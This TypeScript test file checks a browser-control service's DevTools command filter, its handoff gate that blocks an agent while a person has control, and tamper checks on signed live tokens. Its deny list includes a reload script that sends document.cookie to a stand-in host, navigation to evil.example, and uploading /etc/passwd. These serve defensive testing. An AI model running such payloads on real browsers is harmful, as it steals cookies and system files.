// A live link's scopes and the handoff gate (liveScope.ts), and the live token (live.ts): which
// commands a view and a control link may send, what an agent loses while a person has control,
// and that a token's scope cannot be changed by whoever holds it.

import { expect, test } from 'bun:test';
import { filter, gateCommand, handoffRefuses, POLICIES, CONTROL_METHODS, VIEW_METHODS } from './liveScope';
import { isLiveToken, mintLiveToken, readLiveToken, type LiveClaims } from './live';
import { verifyPreviewToken } from '../../../edge/src/previewToken';
import { previewTokenSecret } from '../hmac';

type Sessions = Map<string, { type?: string; url?: string }>;
const web: Sessions = new Map([['S', { type: 'page', url: 'https://a.example/' }]]);
const send = (mode: 'view' | 'control', m: object, sessions: Sessions = web) => filter.command(JSON.stringify(m), sessions, POLICIES[mode]);
const refused = (v: { forward?: string; reply?: string }) => v.forward === undefined && !!v.reply && !!JSON.parse(v.reply).error;

// What the live view sends (apps/web app/dashboard/live-session.ts), in the forms it sends them.
const VIEWER = [
  { method: 'Target.setDiscoverTargets', params: { discover: true } },
  { method: 'Target.getTargets', params: {} },
  { method: 'Target.getTargetInfo', params: { targetId: 'T' } },
  { method: 'Target.attachToTarget', params: { targetId: 'T', flatten: true } },
  { method: 'Target.detachFromTarget', params: { sessionId: 'S' } },
  { method: 'Page.startScreencast', params: { format: 'jpeg', quality: 72, maxWidth: 1600, maxHeight: 1000, everyNthFrame: 1 }, sessionId: 'S' },
  { method: 'Page.screencastFrameAck', params: { sessionId: 1 }, sessionId: 'S' },
  { method: 'Page.captureScreenshot', params: { format: 'jpeg', quality: 72 }, sessionId: 'S' },
  { method: 'Page.stopScreencast', params: {}, sessionId: 'S' },
  { method: 'Runtime.evaluate', params: { expression: 'performance.timeOrigin', returnByValue: true }, sessionId: 'S' },
];
const INPUT = [
  { method: 'Input.dispatchMouseEvent', params: { type: 'mousePressed', x: 5, y: 5, button: 'left', clickCount: 1 }, sessionId: 'S' },
  { method: 'Input.dispatchKeyEvent', params: { type: 'keyDown', key: 'a', text: 'a' }, sessionId: 'S' },
  { method: 'Input.insertText', params: { text: 'hello' }, sessionId: 'S' },
  { method: 'Page.bringToFront', params: {}, sessionId: 'S' },
  { method: 'Page.navigateToHistoryEntry', params: { entryId: 3 }, sessionId: 'S' },
  { method: 'Page.handleJavaScriptDialog', params: { accept: true }, sessionId: 'S' },
];
// What neither scope may send: script, network, storage, cookies, files, navigation, DOM writes.
const NEVER = [
  { method: 'Runtime.evaluate', params: { expression: 'document.cookie', returnByValue: true }, sessionId: 'S' },
  { method: 'Runtime.evaluate', params: { expression: 'performance.timeOrigin', returnByValue: true, includeCommandLineAPI: true }, sessionId: 'S' },
  { method: 'Runtime.callFunctionOn', params: { functionDeclaration: '() => 1' }, sessionId: 'S' },
  { method: 'Network.enable', params: {}, sessionId: 'S' },
  { method: 'Network.getCookies', params: {}, sessionId: 'S' },
  { method: 'Network.getAllCookies', params: {} },
  { method: 'Storage.getCookies', params: {} },
  { method: 'Fetch.enable', params: {}, sessionId: 'S' },
  { method: 'Page.navigate', params: { url: 'https://evil.example/' }, sessionId: 'S' },
  { method: 'Page.reload', params: { scriptToEvaluateOnLoad: 'fetch("//x?"+document.cookie)' }, sessionId: 'S' },
  { method: 'Page.addScriptToEvaluateOnNewDocument', params: { source: '1' }, sessionId: 'S' },
  { method: 'DOM.getDocument', params: {}, sessionId: 'S' },
  { method: 'DOM.setFileInputFiles', params: { files: ['/etc/passwd'] }, sessionId: 'S' },
  { method: 'Target.createTarget', params: { url: 'https://x.example/' } },
  { method: 'Target.closeTarget', params: { targetId: 'T' } },
  { method: 'Target.attachToTarget', params: { targetId: 'T', flatten: false } },
  { method: 'Target.setAutoAttach', params: { autoAttach: true, waitForDebuggerOnStart: true, flatten: true } },
  { method: 'Target.exposeDevToolsProtocol', params: { targetId: 'T' } },
  { method: 'Emulation.setDeviceMetricsOverride', params: { width: 1, height: 1, deviceScaleFactor: 1, mobile: false }, sessionId: 'S' },
  { method: 'Browser.close', params: {} },
  { method: 'Input.dispatchDragEvent', params: { type: 'drop', x: 1, y: 1, data: { items: [], files: ['/etc/passwd'], dragOperationsMask: 1 } }, sessionId: 'S' },
];

test('view: the live view watches; nothing that acts, reads script, network, storage or navigates gets through', () => {
  for (const [i, m] of VIEWER.entries()) expect(send('view', { id: i + 1, ...m })).toEqual({ forward: JSON.stringify({ id: i + 1, ...m }) });
  for (const m of [...INPUT, ...NEVER]) {
    const v = send('view', { id: 9, ...m });
    expect(refused(v)).toBe(true);
    expect(JSON.parse(v.reply!).error.message).toContain('this live link is view only');
  }
});

test('control: the view plus a person\'s hands; still no script, network, storage, cookie or file', () => {
  for (const m of [...VIEWER, ...INPUT]) expect(send('control', { id: 2, ...m }).forward).toBe(JSON.stringify({ id: 2, ...m }));
  for (const m of NEVER) expect(refused(send('control', { id: 3, ...m }))).toBe(true);
  // A plain reload is a person's; one that carries a script is not.
  expect(send('control', { id: 4, method: 'Page.reload', params: {}, sessionId: 'S' }).forward).toBeDefined();
});

test('the browser\'s own pages: a session on chrome://newtab takes no command from either scope', () => {
  const ntp: Sessions = new Map([['N', { type: 'page', url: 'chrome://newtab/' }]]);
  for (const mode of ['view', 'control'] as const) {
    expect(refused(send(mode, { id: 1, method: 'Page.startScreencast', params: {}, sessionId: 'N' }, ntp))).toBe(true);
    expect(refused(send(mode, { id: 1, method: 'Input.insertText', params: { text: 'x' }, sessionId: 'N' }, ntp))).toBe(true);
  }
  // A session this connection never attached is no session at all.
  expect(refused(send('control', { id: 1, method: 'Input.insertText', params: { text: 'x' }, sessionId: 'other' }))).toBe(true);
});

test('both scopes are inside the restricted allowlist, and view inside control', () => {
  for (const m of CONTROL_METHODS) expect(filter.RESTRICTED.methods.has(m)).toBe(true);
  for (const m of VIEW_METHODS) expect(CONTROL_METHODS).toContain(m);
  expect(VIEW_METHODS.filter((m) => m.startsWith('Input.'))).toEqual([]);
});

test('handoff block "input": the agent keeps reading the page, and cannot click, type, navigate or move tabs', () => {
  const gate = { id: 'hnd_X', block: 'input' as const };
  for (const method of ['Input.dispatchMouseEvent', 'Input.insertText', 'Page.navigate', 'Page.reload', 'Target.createTarget', 'Page.bringToFront', 'Target.closeTarget']) {
    const v = gateCommand(JSON.stringify({ id: 5, method, params: {}, sessionId: 'S' }), gate);
    expect('reply' in v).toBe(true);
    const r = JSON.parse((v as { reply: string }).reply);
    expect(r).toEqual({ id: 5, sessionId: 'S', error: { code: -32000, message: `${method} is refused: a person has control of this browser (handoff hnd_X); retry once it ends` } });
  }
  for (const method of ['Runtime.evaluate', 'Page.captureScreenshot', 'DOM.getDocument', 'Page.enable', 'Runtime.runIfWaitingForDebugger', 'Emulation.setDeviceMetricsOverride']) {
    expect(handoffRefuses('input', method)).toBe(false);
  }
});

test('handoff block "all": everything but what keeps the browser responsive', () => {
  for (const method of ['Runtime.evaluate', 'DOM.getDocument', 'Page.captureScreenshot', 'Input.insertText', 'Network.enable']) expect(handoffRefuses('all', method)).toBe(true);
  for (const method of ['Runtime.runIfWaitingForDebugger', 'Target.setAutoAttach', 'Target.detachFromTarget', 'Fetch.continueRequest', 'Browser.getVersion']) {
    expect(handoffRefuses('all', method)).toBe(false);
  }
  // A message that is not a command goes on as it came; an allowed one as it was read.
  expect(gateCommand('not json', { id: 'h', block: 'all' })).toEqual({ forward: 'not json' });
  expect(gateCommand('{"id":1,"method":"Runtime.runIfWaitingForDebugger","sessionId":"S"}', { id: 'h', block: 'all' }))
    .toEqual({ forward: '{"id":1,"method":"Runtime.runIfWaitingForDebugger","sessionId":"S"}' });
  // A duplicate key is judged as the last one, which is what is forwarded.
  const dup = gateCommand('{"id":1,"method":"Runtime.evaluate","method":"Input.insertText"}', { id: 'h', block: 'input' });
  expect('reply' in dup).toBe(true);
});

const claims = (over: Partial<LiveClaims> = {}): LiveClaims => ({
  s: 'sbx_01KX0000000000000000000000', b: 'brw_01KX0000000000000000000000', o: 'org_a', m: 'view',
  k: 'lvl_01KX0000000000000000000000', g: 2, x: Math.floor(Date.now() / 1000) + 60, ...over,
});

test('a live token reads back as signed, and its scope cannot be raised by the client', () => {
  const t = mintLiveToken(claims());
  expect(isLiveToken(t)).toBe(true);
  expect(readLiveToken(t)).toEqual(claims({ x: readLiveToken(t)!.x }));
  // Rewrite the payload to control, keep the signature: refused.
  const [p, body, sig] = t.split('.');
  const raised = Buffer.from(JSON.stringify({ ...JSON.parse(Buffer.from(body!, 'base64url').toString()), m: 'control' })).toString('base64url');
  expect(readLiveToken(`${p}.${raised}.${sig}`)).toBeNull();
  // Another browser, another generation, no handoff binding: refused the same way.
  for (const over of [{ b: 'brw_other' }, { g: 3 }, { h: 'hnd_x' }]) {
    const forged = Buffer.from(JSON.stringify({ ...JSON.parse(Buffer.from(body!, 'base64url').toString()), ...over })).toString('base64url');
    expect(readLiveToken(`${p}.${forged}.${sig}`)).toBeNull();
  }
  expect(readLiveToken(mintLiveToken(claims({ x: Math.floor(Date.now() / 1000) - 1 })))).toBeNull();
  expect(readLiveToken(`${t}x`)).toBeNull();
  expect(readLiveToken(t.replace(/^lv1/, 'lv2'))).toBeNull();
});

test('a live token never opens the CDP port as a preview token', async () => {
  const t = mintLiveToken(claims());
  const secret = previewTokenSecret()!;
  for (const g of [0, 1, 2]) expect(await verifyPreviewToken(t, secret, claims().s, 3000, g)).toBe(false);
  // Its own two signed parts are not a preview token either.
  expect(await verifyPreviewToken(t.split('.').slice(1).join('.'), secret, claims().s, 3000, 2)).toBe(false);
});

test('every CDP method the shared live viewer sends is in its scope: watching in view, input in control', () => {
  const { readFileSync } = require('node:fs') as typeof import('node:fs');
  const { join } = require('node:path') as typeof import('node:path');
  const web = join(import.meta.dir, '../../../web/app');
  const src = ['dashboard/live-session.ts', 'dashboard/BrowsersTab.tsx', 'live/live-page.tsx'].map((f) => readFileSync(join(web, f), 'utf8')).join('\n');
  // Commands only: what goes through send(), cmd() or call(), not the events the viewer reads.
  const sent = new Set([...src.matchAll(/\b(?:send|cmd)\(\s*'([A-Z][A-Za-z]+\.[A-Za-z]+)'/g)].map((m) => m[1]!));
  expect(sent.size).toBeGreaterThan(10);
  const acts = (m: string) => m.startsWith('Input.') || m === 'Page.bringToFront';
  for (const m of sent) {
    expect(CONTROL_METHODS).toContain(m);
    if (!acts(m)) expect(VIEW_METHODS).toContain(m);
  }
});
